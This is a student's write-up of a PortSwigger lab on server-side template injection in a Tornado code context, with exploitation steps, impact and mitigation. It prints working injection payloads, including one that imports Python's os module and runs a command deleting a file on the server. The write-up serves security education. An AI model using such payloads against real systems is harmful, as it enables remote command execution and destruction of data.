# 08. Basic server-side template injection (code context)

**Topic:** SSTI  
**Level:** Practitioner  
**Status:** Verified solved  
**Lab Link:** [Basic server-side template injection (code context)](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context)

## Student Details

- Name: Daksh Jain
- Roll Number: 23bcs10125
- Batch: 2027
- Scaler Mail: daksh.23bcs10125@sst.scaler.com
- Author Mail: dakshjainn2004@gmail.com
- Date: 22 June 2026

## Vulnerability Description

The preferred-name feature places user-controlled data inside a Tornado template expression. Breaking out of the expression allows arbitrary Tornado/Python template code.

## Exploitation Steps

1. Log in as the lab user and post a comment.
2. Change the blog-post-author-display setting and identify the template expression context.
3. Inject a test expression to confirm server-side evaluation.
4. Import the Python os module and execute the command that deletes morale.txt.

## Payloads Used

```text
blog-post-author-display=user.name}}{{7*7}}
```

```text
blog-post-author-display=user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

## Impact

A code-context SSTI flaw bypasses normal string escaping and can result in server-side command execution.

## Mitigation Techniques

Treat template selectors as server-controlled values only. Do not let users choose raw expressions, and validate submitted display options against known constants.

## Key Learning

SSTI payloads often need to escape the current template context before injecting executable syntax.

## Screenshot Evidence

![Live PortSwigger screenshot for lab 08](../../screenshots/08-ssti-basic-server-side-template-injection-code-context.png)

This screenshot was captured from the authenticated PortSwigger Web Security Academy lab page and shows the live lab page/status for this writeup.
